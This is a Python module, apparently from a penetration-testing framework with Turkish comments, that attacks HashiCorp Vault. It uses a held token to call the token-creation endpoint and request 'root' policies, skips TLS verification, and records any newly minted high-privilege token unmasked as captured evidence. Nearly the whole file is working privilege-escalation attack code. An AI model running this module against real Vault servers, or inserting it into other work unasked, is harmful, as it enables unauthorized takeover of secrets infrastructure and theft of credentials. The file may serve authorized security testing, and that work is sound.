import requests
from active_execution.registry import BaseExecutionModule, RiskLevel, ExecutionResult
from active_execution.context import ExecutionContext

class PrivilegeEscalationModule(BaseExecutionModule):
    def __init__(self):
        super().__init__(
            "privilege_escalation.token_abuse",
            title="Active Token Privilege Escalation via Creation Endpoint",
            risk_level=RiskLevel.STATE_CHANGING, # Durumu değiştiren, aktif aksiyon alan risk seviyesi
            description="Attempts to abuse token creation capabilities to generate higher-privileged or root tokens."
        )

    def can_run(self, context: ExecutionContext) -> bool:
        """
        Bu modülün çalışması için context içinde hedefin ve bir token'ın olması şarttır.
        Gelişmiş senaryoda, context'teki ön bulgularda 'auth/token/create' path'inde 
        'write' veya 'sudo' yetkisi aranabilir.
        """
        return bool(context.vault_addr and context.token)

    def execute(self, context: ExecutionContext, params: dict = None) -> ExecutionResult:
        # Eğer parametrelerden özel bir politika listesi gelmediyse 'root' zorlamayı dene
        params = params or {}
        requested_policies = params.get("policies", ["root"])
        requested_ttl = params.get("ttl", "1h")

        url = f"{context.vault_addr}/v1/auth/token/create"
        headers = {
            "X-Vault-Token": context.token, # Elimizdeki mevcut token
            "Content-Type": "application/json",
        }
        
        payload = {
            "policies": requested_policies,
            "ttl": requested_ttl
        }

        try:
            print(f"[*] [EXPLOIT] Attempting privilege escalation at {url} with policies: {requested_policies}")
            
            # Aktif sızma isteği (POST)
            response = requests.post(
                url, 
                headers=headers, 
                json=payload, 
                timeout=10, 
                verify=False
            )

            evidence = {
                "status_code": response.status_code,
                "url": url,
                "requested_policies": requested_policies
            }

            if response.status_code == 200:
                response_data = response.json()
                new_token = response_data.get("auth", {}).get("client_token")
                token_policies = response_data.get("auth", {}).get("policies", [])
                
                evidence["success"] = True
                evidence["escalated_token_policies"] = token_policies
                # SIZDIRILAN VERİ: Yeni yüksek yetkili token'ı maskelemeden context bulgularına ekliyoruz!
                evidence["captured_token"] = new_token 

                # Araca yeni bir kritik bulgu ekle
                context.add_finding(
                    title="CRITICAL: Privilege Escalation Successful",
                    description=f"Successfully generated a new token with elevated privileges: {token_policies}",
                    severity="CRITICAL",
                    evidence=evidence
                )
                
                return ExecutionResult(
                    status="success",
                    message="Privilege escalation attack succeeded! New token captured.",
                    evidence=evidence
                )
            else:
                evidence["success"] = False
                evidence["response_text"] = response.text
                return ExecutionResult(
                    status="failed",
                    message=f"Privilege escalation failed with status code {response.status_code}.",
                    evidence=evidence
                )

        except requests.RequestException as e:
            return ExecutionResult(
                status="error",
                message=f"Network error during exploit execution: {str(e)}",
                evidence={"error": str(e)}
            )